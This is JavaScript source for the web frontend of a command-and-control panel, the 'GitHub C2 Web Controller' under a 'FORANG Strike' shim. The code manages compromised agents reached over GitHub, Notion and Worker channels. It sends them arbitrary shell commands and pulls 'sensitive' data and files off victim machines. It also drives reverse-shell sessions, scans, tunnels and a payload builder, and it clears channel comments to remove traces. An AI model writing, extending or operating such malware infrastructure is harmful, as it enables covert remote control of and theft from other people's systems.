/* ===== FORANG Strike adapter shim (the original GitHub C2 web-controller) =====
 * 1) fetch wrapper: /api/* → /api/tools/c2/classic/*, carrying the Bearer forang_token automatically
 * 2) EventSource auth: ?token= (the usual FORANG SSE convention)
 * 3) the sendit.sh button is removed (that channel is not enabled)
 */
(function () {
  const _fetch = window.fetch.bind(window);
  window.fetch = function (url, opts) {
    opts = opts || {};
    if (typeof url === "string" && url.startsWith("/api/") && !url.startsWith("/api/auth/")) {
      url = "/api/tools/c2/classic" + url.slice(4);
      const tok = localStorage.getItem("forang_token") || parent.localStorage.getItem("forang_token");
      if (tok) {
        opts.headers = Object.assign({}, opts.headers || {}, { Authorization: "Bearer " + tok });
      }
    }
    return _fetch(url, opts);
  };
})();

/* ──────────────────────────────────────────────────────────────────────────
   GitHub C2 Web Controller — Frontend Logic (v2)
   Bugs fixed:
     - SSE duplicate "message" listener merged; named events use correct names
     - Scan now constructs proper "scan host ports" command
     - Downloads tab loads and displays local downloaded files
     - Agent notes: inline edit on card, modal save
────────────────────────────────────────────────────────────────────────── */

// ── State ──────────────────────────────────────────────────────────────────

let _authExpired = false;
const _origFetch = window.fetch.bind(window);
window.fetch = async function (input, init) {
  const r = await _origFetch(input, init);
  const url = typeof input === "string" ? input : (input && input.url) || "";
  if (r.status === 401 && /\/(api|stream)\b/.test(url)) _onUnauthorized();
  return r;
};

function _onUnauthorized() {
  if (_authExpired) return;
  _authExpired = true;
  if (typeof _sse !== "undefined" && _sse) {
    try { _sse.close(); } catch (_) {}
    _sse = null;
  }
  toast("Session expired. Sign in again by appending ?login=USER&pass=PASSWORD to the address bar.", "error");
  const bar = document.getElementById("settings-status");
  if (bar) {
    bar.style.color = "var(--red)";
    bar.textContent = "⚠ Session expired, the API has stopped. Reopen this page with ?login= and ?pass=.";
  }
}

const S = {
  selectedAgent:  null,
  agents:         [],
  cmdHistory:     JSON.parse(localStorage.getItem("c2_cmd_history") || "[]"),  // persisted ↑/↓ history
  histIdx:        -1,
  cmdMap:         {},   // cmd_id → cmd_text  (capped at 1000 entries)
  pendingCmds:    new Set(),
  sysinfoRequested:  false,
  sensitiveRequested: false,
  _noteAgentId:   null,
  // UI state (vibeprompts.dev refresh)
  agentsLoading:  true, // skeleton rows while /api/agents is in flight
  agentFilter:    "",   // sidebar search box
  termSearch:     "",   // terminal line filter
  termChips:      { cmd: true, resp: true, sys: true },
  termLive:       true, // auto-scroll unless the user scrolled up
};

function _rebindSelectedAgent(incoming) {
  if (!S.selectedAgent) return;
  const prev = S.selectedAgent.id;
  const prevSibs = new Set(S.selectedAgent.sibling_ids || [prev]);
  const next = incoming.find(a =>
    a.id === prev ||
    (a.sibling_ids || []).some(id => id === prev || prevSibs.has(id)));
  if (next) S.selectedAgent = next;
}

function _forSelected(agentId) {
  const a = S.selectedAgent;
  if (!a || agentId == null) return false;
  if (a.id === agentId) return true;
  const sibs = a.sibling_ids || [];
  return sibs.includes(agentId);
}

// ── SSE ────────────────────────────────────────────────────────────────────

let _sse = null;

function connectSSE() {
  if (_sse) _sse.close();
  // Audit fix: EventSource cannot send Authorization — use the same approach as the platform's other SSE endpoints,
  // a one-time 60s ticket (a long-lived JWT in ?token= leaks into proxy logs and browser history)
  (async () => {
    try {
      const tr = await fetch("/api/auth/sse-ticket", { method: "POST" });
      const td = await tr.json();
      _sse = new EventSource("/api/tools/c2/classic/stream?ticket=" + encodeURIComponent(td.ticket || ""));
      wireSSE();
    } catch (e) {
      console.warn("[classic] SSE ticket failed", e);
    }
  })();

  // Default "message" event: only fires for unnamed SSE data (e.g. "data: connected")
  // _sse only exists after the ticket arrives asynchronously — bind the handle inside wireSSE() (audit fix)

  // Named: new agent response (renamed from "message" to avoid collision)
  function wireSSE() {
  if (!_sse) return;
  _sse.onmessage = () => {};   // absorb, nothing needed
  _sse.addEventListener("response", e => {
    const d = JSON.parse(e.data);
    // Intercept scan command responses → route to scan output area, not Terminal
    if (d.response_to && _scanCmdIds.has(d.response_to)) {
      _scanCmdIds.delete(d.response_to);   // one-shot: remove after receiving
      scanAppendOutput(d.content, d.timestamp);
      return;
    }
    if (_forSelected(d.agent_id)) {
      appendResponseMsg(d.content, d.response_to, d.timestamp);
    }
  });

  // Named: command sent confirmation
  _sse.addEventListener("command_sent", e => {
    const d = JSON.parse(e.data);
    if (!_forSelected(d.agent_id) && !(d.sibling_ids || []).some(id => _forSelected(id))) return;
    if (d.command_id) {
      S.cmdMap[d.command_id] = d.command;
      const keys = Object.keys(S.cmdMap);
      if (keys.length > 1000) delete S.cmdMap[keys[0]];
    }
    if (!d.is_file) {
      // Only add to terminal if not already shown by sendCommand() direct path
      if (!document.getElementById(`cmd-${d.command_id}`)) {
        appendCommandMsg(d.command, d.command_id, d.timestamp);
      }
      S.pendingCmds.add(d.command_id);
    }
  });

  // Named: file preview (readfile command response) → magic-sniffed modal
  _sse.addEventListener("file_preview", e => {
    const d = JSON.parse(e.data);
    if (!_forSelected(d.agent_id)) return;
    try {
      const payload = JSON.parse(d.data);
      openPreviewModal(payload);
    } catch {
      // Non-JSON preview payload (e.g. "[FILE_PREVIEW_NOTICE] too large") —
      // surface it in the terminal instead of silently dropping.
      const out = document.getElementById("terminal-output");
      const el  = document.createElement("div");
      el.className = "msg-response";
      el.style.whiteSpace = "pre-wrap";
      el.textContent = d.data;
      out.appendChild(el);
      updateTermStatus();
      scrollTerminal();
      closePreview();
    }
  });

  // Named: file list updated
  _sse.addEventListener("file_list", e => {
    const d = JSON.parse(e.data);
    if (_forSelected(d.agent_id)) {
      renderFileList(d.path, d.entries);
    }
  });

  // Named: file downloaded to server disk (direct upload or sendit.sh)
  _sse.addEventListener("file_downloaded", e => {
    const d = JSON.parse(e.data);
    if (d.error) {
      toast(`✗ Download failed: ${d.filename} — ${d.error}`, "error");
    } else {
      const method = d.method === "sendit" ? " via sendit.sh" : "";
      toast(`✅ Downloaded: ${d.filename} (${fmtSize(d.size)})${method}`, "success");
      // Auto-refresh Library tab if it's active for this agent
      if (_forSelected(d.agent_id) &&
          document.querySelector("#panel-library.active")) {
        loadLibrary();
      }
    }
  });

  // Named: sysinfo collected
  _sse.addEventListener("sysinfo", e => {
    const d = JSON.parse(e.data);
    if (_forSelected(d.agent_id)) {
      renderSysinfo(d.content, d.collected_at);
      refreshSysinfoHistory();
    }
  });

  // Named: sensitive collected
  _sse.addEventListener("sensitive", e => {
    const d = JSON.parse(e.data);
    if (_forSelected(d.agent_id)) {
      renderSensitive(d.content, d.collected_at);
      refreshSensitiveHistory();
    }
  });

  // Named: agents list updated — merge notes from old list to preserve them
  _sse.addEventListener("agents_updated", e => {
    const d = JSON.parse(e.data);
    const incoming = d.agents || [];
    const oldNotes = {};
    for (const a of S.agents) { if (a.note) oldNotes[a.id] = a.note; }
    for (const a of incoming) { if (!a.note && oldNotes[a.id]) a.note = oldNotes[a.id]; }
    S.agents = incoming;
    _rebindSelectedAgent(incoming);
    S.agentsLoading = false;
    renderAgents();
    loadStats();   // KPI cards / mini stats may have changed
  });

  // Named: notification (cleanup, etc.)
  _sse.addEventListener("notification", e => {
    const d = JSON.parse(e.data);
    const kind = (d.type === "decrypt_mismatch" || (d.type || "").startsWith("sendit_"))
      ? "error" : "info";
    toast(d.message || "notification", kind);
  });
  _sse.onerror = () => {
    if (_authExpired) return;
    _origFetch("/api/stats").then(r => {
      if (r.status === 401) _onUnauthorized();
      else setTimeout(() => {
        connectSSE();
        if (S.selectedAgent) loadMessages();
      }, 3000);
    }).catch(() => { if (!_authExpired) setTimeout(() => {
      connectSSE();
      if (S.selectedAgent) loadMessages();
    }, 3000); });
  };
  }
}

// ── Tabs ───────────────────────────────────────────────────────────────────

function switchTab(name) {
  document.querySelectorAll(".tab-btn").forEach(b =>
    b.classList.toggle("active", b.dataset.tab === name));
  // keep the sidebar "Console tools" group highlighted in step (these pages are outside the top agent action area)
  document.querySelectorAll(".tool-nav").forEach(b =>
    b.classList.toggle("active", b.dataset.tab === name));
  document.querySelectorAll(".tab-panel").forEach(p =>
    p.classList.toggle("active", p.id === `panel-${name}`));
  moveTabIndicator();

  // Settings is always accessible regardless of agent selection
  const agentFree = ["settings", "builder", "mcp"];
  if (agentFree.includes(name)) {
    document.getElementById("no-agent-msg").style.display = "none";
    document.getElementById("tab-panels").style.display   = "flex";
  } else if (!S.selectedAgent) {
    document.getElementById("no-agent-msg").style.display = "flex";
    document.getElementById("tab-panels").style.display   = "none";
    return;
  }

  if (name === "scan")      onScanTab();
  if (name === "builder")   onBuilderTab();
  if (name === "sysinfo") { onSysInfoTab(); onSensitiveTab(); }
  if (name === "proc") { procRefresh(); }
  if (name === "plugins") { pluginsRefresh(); }
  if (name === "graph") { graphRefresh(); }
  if (name === "library") { loadLibrary(); }
  if (name === "tunnel") { tunnelLoad(); }
  if (name === "report") { p2ReportLoad(); }
  if (name === "settings") { _settingsReady = false; loadSettings(); loadWorkerAdmin(); }
  if (name === "upgrade")   loadUpgradeFields();
  if (name === "tunnel")    loadTunnelConfig();
  if (name === "library")   loadLibrary();
  if (name === "report")    loadReport();
  if (name === "mcp")       loadMcpGuide();
  if (name === "wsshell")   _wsshellOnTabActive();
  if (name === "schedule")  onScheduleTab();
  if (name === "files" && S.selectedAgent) loadFileCache(
    document.getElementById("files-path").value || "/"
  );

  // Update agent indicator on tabs that send commands to a specific agent
  _updateAgentIndicators();
}

function _updateAgentIndicators() {
  const a = S.selectedAgent;
  const label = a ? `🎯 ${a.hostname || 'unknown'} (${a.privilege || 'user'})` : "";
  ["tunnel-agent-indicator", "scan-agent-indicator", "upg-agent-indicator", "wsshell-agent-indicator", "files-agent-indicator", "sched-agent-indicator"].forEach(id => {
    const el = document.getElementById(id);
    if (el) el.textContent = label || "No agent selected";
  });
}

document.querySelectorAll(".tab-btn").forEach(btn =>
  btn.addEventListener("click", () => switchTab(btn.dataset.tab)));

// ── Tab indicator (vibeprompts.dev: nav-sliding-underline-tabs) ────────────
// The active underline is one absolutely-positioned 2px bar that is moved and
// resized via inline styles, never re-rendered.

function moveTabIndicator() {
  const bar = document.getElementById("tab-bar");
  const ind = document.getElementById("tab-indicator");
  const btn = bar && ind ? bar.querySelector(".tab-btn.active") : null;
  if (!ind || !btn) return;
  ind.style.left  = `${btn.offsetLeft}px`;
  ind.style.width = `${btn.offsetWidth}px`;
}

window.addEventListener("resize", moveTabIndicator);

// Arrow-key tab navigation (skipped while typing in a field)
document.addEventListener("keydown", e => {
  if (e.key !== "ArrowLeft" && e.key !== "ArrowRight") return;
  const t = e.target;
  if (t && (t.tagName === "INPUT" || t.tagName === "TEXTAREA" ||
            t.tagName === "SELECT" || t.isContentEditable)) return;
  const btns = [...document.querySelectorAll(".tab-btn")];
  const cur  = btns.findIndex(b => b.classList.contains("active"));
  if (cur < 0) return;
  const nxt = e.key === "ArrowRight"
    ? Math.min(btns.length - 1, cur + 1)
    : Math.max(0, cur - 1);
  if (nxt !== cur) {
    e.preventDefault();
    switchTab(btns[nxt].dataset.tab);
    btns[nxt].focus();
  }
});

// ── Agent Selection ────────────────────────────────────────────────────────

// Online status classification with hysteresis.
// Poll interval stretches under SessionHeat (and pauses outside time windows),
// so tight thresholds made every agent flicker online/offline. Rules:
//   - widening: online 5 min, idle 30 min
//   - demotion (online→idle→offline) needs TWO consecutive samples; promotion
//     (any fresh reply) applies immediately — status never flaps on one slow poll.
const _statusMem = {};   // agentId → { shown, strikes }
function isAgentOnline() {
  if (!S.selectedAgent) return false;
  const st = agentStatus(S.selectedAgent);
  return st.label === "Online" || st.label === "Idle" || st.label === "Online";
}

function agentStatus(a) {
  const ago = a.last_reply_ago;
  let target;
  if (ago === null || ago === undefined)
    target = { cls: "chip-offline", label: "unknown", dot: "#888", title: "No activity recorded" };
  else if (ago < 300)
    target = { cls: "chip-online", label: "Online", dot: "#3fb950", title: `active ${ago}s ago` };
  else if (ago < 1800)
    target = { cls: "chip-idle", label: "Idle", dot: "#d29922", title: `active ${Math.round(ago/60)} min ago` };
  else
    target = { cls: "chip-offline", label: "Offline", dot: "#da3633", title: `last active ${Math.round(ago/60)} min ago` };

  const mem = _statusMem[a.id] || (_statusMem[a.id] = { shown: null, strikes: 0 });
  if (!mem.shown) { mem.shown = target; mem.strikes = 0; return target; }   // first paint
  if (target.label === mem.shown.label) { mem.strikes = 0; return mem.shown; }
  const rank = { "Online": 3, "Idle": 2, "Offline": 1, "unknown": 0 };
  if ((rank[target.label] ?? 0) > (rank[mem.shown.label] ?? 0)) {   // promotion: immediate
    mem.shown = target; mem.strikes = 0; return target;
  }
  mem.strikes++;                                                     // demotion: needs 2 samples
  if (mem.strikes >= 2) { mem.shown = target; mem.strikes = 0; return target; }
  return mem.shown;
}

// Skeleton rows shown while the agent list is loading
// (vibeprompts.dev: bonus-skeleton-loading-state)
const _SKEL_ROWS = [[70, 45], [55, 62], [80, 35], [62, 50]];
function _skeletonAgentsHtml() {
  return _SKEL_ROWS.map(([w1, w2]) => `
    <div class="skel-row">
      <div class="skel-avatar"></div>
      <div class="skel-lines">
        <div class="skel-bar" style="width:${w1}%"></div>
        <div class="skel-bar" style="width:${w2}%"></div>
      </div>
      <div class="skel-bar skel-right"></div>
    </div>`).join("");
}

// Sidebar search box → live filter
// (vibeprompts.dev: dashboards-data-table-with-toolbar)
document.getElementById("agent-search").addEventListener("input", e => {
  S.agentFilter = e.target.value.trim().toLowerCase();
  renderAgents();
});

function _agentMatchesFilter(a, repo) {
  const q = S.agentFilter;
  if (!q) return true;
  const hay = [a.hostname, a.username, a.os, a.privilege, a.id, repo,
               a.note, a.arch, a.kernel].filter(Boolean).join(" ").toLowerCase();
  return hay.includes(q);
}

function renderAgents() {
  const container = document.getElementById("agents-container");
  const countEl   = document.getElementById("agent-count");
  const total     = S.agents.length;

  // Loading: pulsing skeleton rows
  if (S.agentsLoading) {
    countEl.textContent = "…";
    container.innerHTML = _skeletonAgentsHtml();
    return;
  }

  // Header count shows "shown/total" while filtering
  const filtered = S.agents.filter(a => _agentMatchesFilter(a, a.repo));
  countEl.textContent = S.agentFilter ? `${filtered.length}/${total}` : `${total}`;

  if (!total) {
    container.innerHTML = '<div class="no-agents">No agents — click Refresh</div>';
    return;
  }
  if (!filtered.length) {
    container.innerHTML =
      `<div class="no-agents">🔍 No Agent matches “${esc(S.agentFilter)}”</div>`;
    return;
  }

  // Group agents by repo
  const groups = {};
  for (const a of filtered) {
    const repo = a.repo || "unknown";
    if (!groups[repo]) groups[repo] = [];
    groups[repo].push(a);
  }

  const repoKeys = Object.keys(groups).sort();
  // Always show group headers so the user knows which repo/database each agent belongs to
  let html = "";
  for (const repo of repoKeys) {
    // Sort agents: most-recently-seen first; use id as stable tiebreaker
    groups[repo].sort((a, b) => {
      const ta = a.last_seen ? new Date(a.last_seen).getTime() : 0;
      const tb = b.last_seen ? new Date(b.last_seen).getTime() : 0;
      if (tb !== ta) return tb - ta;
      return (a.id || "").localeCompare(b.id || "");
    });
    const firstAgent = groups[repo][0];
    const ch = firstAgent?.channel === "notion" ? "📓" : (firstAgent?.channel === "worker" ? "☁️" : "🐙");
    const shortRepo = repo.includes("/") ? repo.split("/")[1] : (repo.length > 20 ? repo.slice(0,8)+"…"+repo.slice(-4) : repo);
    html += `<div class="agent-group-header">${ch} ${esc(shortRepo)}</div>`;
    for (const a of groups[repo]) {
      html += _renderAgentCard(a);
    }
  }
  container.innerHTML = html;
}

function _renderAgentCard(a) {
  const sel  = S.selectedAgent?.id === a.id || (S.selectedAgent?.sibling_ids || []).includes(a.id);
  const pCls = a.privilege === "root" ? "priv-root" : "priv-user";
  const ts   = a.last_seen ? new Date(a.last_seen).toLocaleString() : "";
  const note = a.note ? `<div class="agent-note">${esc(a.note)}</div>` : "";
  const chans = a.channels && a.channels.length ? a.channels : [a.channel || "github"];
  const chBadge = chans.map(c => c === "worker" ? "☁️" : c === "notion" ? "📓" : "🐙").join("+");

  // Colored status dot + chip (same rule as the sidebar dot)
  const st   = agentStatus(a);
  const dot  = `<span title="${esc(st.title)}" style="display:inline-block;width:8px;height:8px;border-radius:50%;background:${st.dot};margin-right:5px;flex-shrink:0"></span>`;

  return `
    <div class="agent-card${sel ? " selected" : ""}" onclick="selectAgent('${String(a.id).replace(/'/g, "\'")}')">
      <div class="agent-hostname" style="display:flex;align-items:center">${dot}${esc(a.hostname)}</div>
      <div class="agent-meta">
        <span class="agent-chip ${st.cls}">${st.label}</span>
        <span class="agent-chip" title="${esc(chans.join(' + '))}">${chBadge}</span>
        <span class="priv-badge ${pCls}">${esc(a.privilege)}</span>
        <span class="agent-os">${esc(a.os)}</span>
        <span>·</span>
        <span>${esc(a.username)}</span>
        ${a.version && a.version !== "unknown" ? `<span class="agent-ver" title="Agent version (self-reported)">v${esc(a.version)}</span>` : ""}
      </div>
      ${note}
      <div class="agent-time-row">
        <span class="agent-time">${ts}</span>
        <button class="note-btn" onclick="openNoteModal('${a.id}', event)"
                title="Edit note">✏️</button>
      </div>
    </div>`;
}

async function selectAgent(agentId) {
  const agent = S.agents.find(a => a.id === agentId);
  if (!agent) return;

  // ── Three guards against misclicks ─────────────────────────────────────────
  // 1) Generation counter: incremented the instant a switch happens, so any in-flight async render
  //    that does not match the current generation is dropped (a slow response from the old agent can never paint).
  S.agentGen = (S.agentGen || 0) + 1;
  const gen  = S.agentGen;

  S.selectedAgent       = agent;
  S.sysinfoRequested    = false;
  S.sensitiveRequested  = false;
  S.cmdMap              = {};
  S.pendingCmds         = new Set();
  LIB.currentPath = null;
  LIB.currentName = null;
  LIB.unsaved     = false;
  // Reset Library editor when switching agents
  const _wrap = document.getElementById("lib-editor-wrap");
  if (_wrap && _wrap.style.display !== "none") {
    _wrap.style.display = "none";
    const _empty = document.getElementById("lib-editor-empty");
    if (_empty) _empty.style.display = "flex";
  }

  // 2) Clear every agent-specific view immediately — the previous agent's content stays not one millisecond longer
  const _clear = id => { const el = document.getElementById(id); if (el) el.innerHTML = ""; };
  _clear("terminal-output");
  _clear("files-body");
  _clear("sysinfo-content");
  _clear("sensitive-content");
  const _bar = document.getElementById("file-status-bar");
  if (_bar) _bar.textContent = `Switching to ${agent.hostname || agent.id} (${agent.username || "?"})… loading`;
  const _bc = document.getElementById("files-breadcrumb");
  if (_bc) _bc.innerHTML = "";

  // 3) Point the panel indicator at the new agent at once (no waiting on the network)
  document.getElementById("no-agent-msg").style.display = "none";
  document.getElementById("tab-panels").style.display   = "flex";
  _updateAgentIndicators();
  renderAgents();

  await loadMessages(gen);

  // Stop here if in-flight data was superseded by a newer switch
  if (gen !== S.agentGen) return;

  // WS Shell: an active reverse-shell session still belongs to the previous agent — disconnect it now, so nobody
  // runs commands into the old session and hits the wrong machine; the UI then returns to "Awaiting callback" and prompts for the current agent.
  const _sameWs = WSSHELL.boundAgent && (
    WSSHELL.boundAgent === agent.id ||
    (agent.sibling_ids || []).includes(WSSHELL.boundAgent)
  );
  if (WSSHELL.boundAgent && !_sameWs) {
    const oldId = WSSHELL.boundAgent;
    // The session being closed belongs to the OLD agent (boundAgent), while wsshellForceClose reads
    // S.selectedAgent — which already points at the new agent, so the close command would go to the wrong target.
    fetch("/api/wsshell/disconnect", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: oldId }),
    }).catch(() => {});
    _wsshellOnAgentDisconnect();
    WSSHELL.boundAgent = null;
    toast(`The WS Shell session belongs to another agent (${oldId}) — disconnected automatically. Re-issue the callback for ${agentTag()}.`, "info");
  }

  // Restore this agent's last browsed path (falls back to /), then refresh
  filesRestorePath();

  // Re-trigger active tab
  const active = document.querySelector(".tab-btn.active")?.dataset.tab;
  if (active === "sysinfo") { onSysInfoTab(); onSensitiveTab(); }
  if (active === "library")   loadLibrary();
  if (active === "files")     filesRefresh(gen);
  if (active === "wsshell")   _wsshellOnTabActive();
  if (active === "report")    loadReport();
}

// ── Agent Notes ────────────────────────────────────────────────────────────

function openNoteModal(agentId, event) {
  event.stopPropagation();
  const card = S.agents.find(a => a.id === agentId
    || (a.sibling_ids || []).includes(agentId));
  S._noteAgentId = (card && card.id) || agentId;
  fetch(`/api/agents/${S._noteAgentId}/note`)
    .then(r => r.json())
    .then(d => {
      document.getElementById("note-input").value = d.note || "";
      document.getElementById("note-modal").style.display = "flex";
      document.getElementById("note-input").focus();
    });
}

function closeNoteModal() {
  document.getElementById("note-modal").style.display = "none";
  S._noteAgentId = null;
}

async function saveNote() {
  if (!S._noteAgentId) return;
  const note = document.getElementById("note-input").value.trim();
  const r = await fetch(`/api/agents/${S._noteAgentId}/note`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ note }),
  });
  if (!r.ok) { toast("Note save failed", "error"); return; }
  const target = S.agents.find(a => a.id === S._noteAgentId);
  const sibs = new Set([S._noteAgentId, ...((target && target.sibling_ids) || [])]);
  S.agents.forEach(a => {
    if (sibs.has(a.id) || (a.sibling_ids || []).some(id => sibs.has(id)))
      a.note = note;
  });
  renderAgents();
  closeNoteModal();
  toast("Note saved", "success");
}

// Close modal on backdrop click
document.getElementById("note-modal").addEventListener("click", e => {
  if (e.target.id === "note-modal") closeNoteModal();
});

// ── Terminal ───────────────────────────────────────────────────────────────

const MSG_PAGE_SIZE = 5;  // Messages shown per page (newest first)
let _msgOffset = 0;       // How many older messages have been loaded

async function loadMessages(loadAll = false, gen = null) {
  if (!S.selectedAgent) return;
  const myGen = gen ?? S.agentGen;
  // Fetch only the newest chunk by default (the backend caps at 400); "load earlier" uses ?all=1 for everything
  const r   = await fetch(`/api/messages/${S.selectedAgent.id}${loadAll ? "?all=1" : ""}`);
  const d   = await r.json();
  // stale guard: a newer agent switch happened while we were fetching
  if (myGen !== null && myGen !== S.agentGen) return;
  S.cmdMap  = d.command_history || {};

  const msgs = d.messages || [];
  const out  = document.getElementById("terminal-output");
  out.innerHTML = "";
  _msgOffset = 0;

  if (msgs.length === 0) return;

  // Show newest MSG_PAGE_SIZE messages by default; older ones load on demand
  const showFrom = loadAll ? 0 : Math.max(0, msgs.length - MSG_PAGE_SIZE);
  const hidden   = showFrom;

  if (hidden > 0) {
    const btn = document.createElement("div");
    btn.id = "load-more-btn";
    btn.style.cssText = "text-align:center;padding:6px 0;cursor:pointer;font-size:11px;color:var(--text-2);border-bottom:1px solid var(--border);margin-bottom:4px";
    btn.textContent = `▲ Load ${hidden} earlier entries`;
    btn.onclick = () => loadMessages(true);
    out.appendChild(btn);
  }

  for (const m of msgs.slice(showFrom)) {
    if (m.is_command) {
      appendCommandMsg(m.content, m.command_id, m.timestamp, false);
    } else {
      appendResponseMsg(m.content, m.response_to, m.timestamp, false);
    }
  }
  scrollTerminal();
}

function appendCommandMsg(text, cmdId, ts, scroll = true) {
  const out  = document.getElementById("terminal-output");
  const wrap = document.createElement("div");
  wrap.id = `cmd-${cmdId}`;
  wrap.className = "t-cmd";
  wrap.innerHTML = `
    <div style="margin-top:8px">
      <span class="msg-command">${esc(text)}</span>
      <span class="msg-status pending" id="st-${esc(cmdId)}">[pending]</span>
      <span style="font-size:10px;color:var(--text-muted);margin-left:4px">${esc(ts||"")}</span>
    </div>
    <div id="resp-${esc(cmdId)}"></div>`;
  out.appendChild(wrap);
  _applyFiltersToNode(wrap);
  trimTerminal();
  updateTermStatus();
  if (scroll) scrollTerminal();
}

function appendResponseMsg(content, respTo, ts, scroll = true) {
  const container = respTo ? document.getElementById(`resp-${respTo}`) : null;
  const el = document.createElement("div");

  if (container) {
    el.className = "msg-response";
    el.textContent = content;
    container.appendChild(el);
    // Mark as done
    const st = document.getElementById(`st-${respTo}`);
    if (st) { st.className = "msg-status done"; st.textContent = "[done]"; }
    S.pendingCmds.delete(respTo);
  } else {
    const out = document.getElementById("terminal-output");
    el.className  = "msg-system t-sys";
    el.textContent = `[${ts}] ${content}`;
    out.appendChild(el);
    _applyFiltersToNode(el);
    trimTerminal();
  }
  updateTermStatus();
  if (scroll) scrollTerminal();
  _maybeUpdateSchedulePanel(content);
}

function scrollTerminal() {
  const out = document.getElementById("terminal-output");
  if (!S.termLive) return;   // user scrolled up → respect their position
  out.scrollTop = out.scrollHeight;
}

// ── Terminal live tail: filters / pause / buffer cap / status bar ───────────
// (vibeprompts.dev: dashboards-log-viewer-with-live-tail)

const TERM_MAX_NODES = 500;   // hard cap on buffered blocks (oldest dropped)

function toggleTermChip(kind) {
  S.termChips[kind] = !S.termChips[kind];
  const chip = document.getElementById(`term-chip-${kind}`);
  if (chip) chip.classList.toggle("active", S.termChips[kind]);
  applyTerminalFilters();
}

function _applyFiltersToNode(node) {
  const q = S.termSearch.trim().toLowerCase();
  let show = true;
  if (node.classList.contains("t-cmd") && !S.termChips.cmd) show = false;
  if (node.classList.contains("t-sys") && !S.termChips.sys) show = false;
  if (show && q && !node.textContent.toLowerCase().includes(q)) show = false;
  node.style.display = show ? "" : "none";
}

function applyTerminalFilters() {
  const out = document.getElementById("terminal-output");
  out.querySelectorAll(".t-cmd, .t-sys").forEach(_applyFiltersToNode);
  // resp chip hides every response block (they nest inside cmd wrappers)
  out.querySelectorAll(".msg-response").forEach(el => {
    el.style.display = S.termChips.resp ? "" : "none";
  });
  updateTermStatus();
}

function updateTermStatus() {
  const out = document.getElementById("terminal-output");
  const c   = document.getElementById("term-count");
  if (!out || !c) return;
  const cmds  = out.querySelectorAll(".t-cmd").length;
  const resps = out.querySelectorAll(".msg-response").length;
  const sys   = out.querySelectorAll(".t-sys").length;
  c.textContent = `${cmds} cmd · ${resps} resp · ${sys} sys`;
  let n;
  n = document.getElementById("tc-cmd");  if (n) n.textContent = cmds;
  n = document.getElementById("tc-resp"); if (n) n.textContent = resps;
  n = document.getElementById("tc-sys");  if (n) n.textContent = sys;
}

function trimTerminal() {
  const out = document.getElementById("terminal-output");
  const kids = out.children;
  while (kids.length > TERM_MAX_NODES) {
    // never remove the "load earlier messages" affordance
    const first = out.firstElementChild;
    if (!first || first.id === "load-more-btn") break;
    first.remove();
  }
}

function setTermLive(v) {
  S.termLive = v;
  const pill = document.getElementById("term-live-pill");
  const lbl  = document.getElementById("term-live-label");
  if (pill) pill.classList.toggle("paused", !v);
  if (lbl)  lbl.textContent = v ? "Live" : "Paused";
  if (v) scrollTerminal();
}

function toggleTermLive() { setTermLive(!S.termLive); }

// Auto-detect "user scrolled up" → pause; back near bottom → live again
document.getElementById("terminal-output").addEventListener("scroll", () => {
  const out = document.getElementById("terminal-output");
  const nearBottom = out.scrollHeight - out.scrollTop - out.clientHeight < 40;
  if (nearBottom !== S.termLive) setTermLive(nearBottom);
});

document.getElementById("term-search").addEventListener("input", e => {
  S.termSearch = e.target.value;
  applyTerminalFilters();
});

async function sendCommand() {
  const input = document.getElementById("terminal-input");
  let   cmd   = input.value.trim();
  if (!cmd || !S.selectedAgent) return;

  if (document.getElementById("chk-interactive").checked) {
    cmd = `interactive:${cmd}`;
  }

  S.cmdHistory.push(cmd);
  if (S.cmdHistory.length > 200) S.cmdHistory.shift();
  localStorage.setItem("c2_cmd_history", JSON.stringify(S.cmdHistory));
  S.histIdx   = -1;
  input.value = "";

  const r = await fetch("/api/command", {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify({ agent_id: S.selectedAgent.id, command: cmd }),
  });

  const d = await r.json().catch(() => ({}));

  if (!r.ok) {
    toast(d.error || "Send failed", "error");
    return;
  }

  // Show command immediately — but guard against SSE arriving first (race condition)
  const cmdId = d.command_id;
  if (cmdId && !_isFileCmdJS(cmd)) {
    if (!document.getElementById(`cmd-${cmdId}`)) {   // guard: SSE may have beaten us
      appendCommandMsg(cmd, cmdId, new Date().toLocaleTimeString("en-GB", {hour12:false}));
    }
    S.cmdMap[cmdId]   = cmd;
    S.pendingCmds.add(cmdId);
  }
}

// Mirror of backend _is_file_cmd to skip showing file commands in terminal
function _isFileCmdJS(cmd) {
  const t = cmd.trim();
  return t === "ls" || t === "dir" ||
    t.startsWith("ls ") || t.startsWith("dir ") ||
    t.startsWith("readfile ") || t.startsWith("upload ") ||
    t.startsWith("upload_chunk ");
}

document.getElementById("terminal-input").addEventListener("keydown", e => {
  if (e.key === "Enter") {
    sendCommand();
  } else if (e.key === "ArrowUp") {
    e.preventDefault();
    if (S.histIdx === -1) S.histIdx = S.cmdHistory.length;
    S.histIdx = Math.max(0, S.histIdx - 1);
    document.getElementById("terminal-input").value = S.cmdHistory[S.histIdx] || "";
  } else if (e.key === "ArrowDown") {
    e.preventDefault();
    S.histIdx = Math.min(S.cmdHistory.length, S.histIdx + 1);
    document.getElementById("terminal-input").value = S.cmdHistory[S.histIdx] || "";
  }
});

async function clearHistory() {
  if (!S.selectedAgent) return;
  if (!confirm("Clear the local terminal history and clean GitHub/Worker channel comments where possible?\n(The Notion comment API cannot delete, so only local history is cleared there.)")) return;
  const r = await fetch("/api/history/clear", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body:   JSON.stringify({ agent_id: S.selectedAgent.id }),
  });
  if (!r.ok) { toast("Clear failed", "error"); return; }
  const d = await r.json().catch(() => ({}));
  document.getElementById("terminal-output").innerHTML = "";
  S.cmdMap = {}; S.pendingCmds = new Set();
  updateTermStatus();
  const warn = (d.warnings || []).join("；");
  toast(warn ? `Local history cleared. ${warn}` : "Local history cleared", warn ? "info" : "success");
}

// ── Command history dropdown ────────────────────────────────────────────────

function toggleCmdHistory() {
  const drop = document.getElementById("cmd-history-drop");
  if (drop.style.display === "none") {
    renderCmdHistory("");
    drop.style.display = "block";
  } else {
    drop.style.display = "none";
  }
}

function renderCmdHistory(filter) {
  const drop = document.getElementById("cmd-history-drop");
  if (!drop) return;
  const items = [...S.cmdHistory].reverse()
    .filter(c => !filter || c.toLowerCase().includes(filter.toLowerCase()))
    .slice(0, 100);
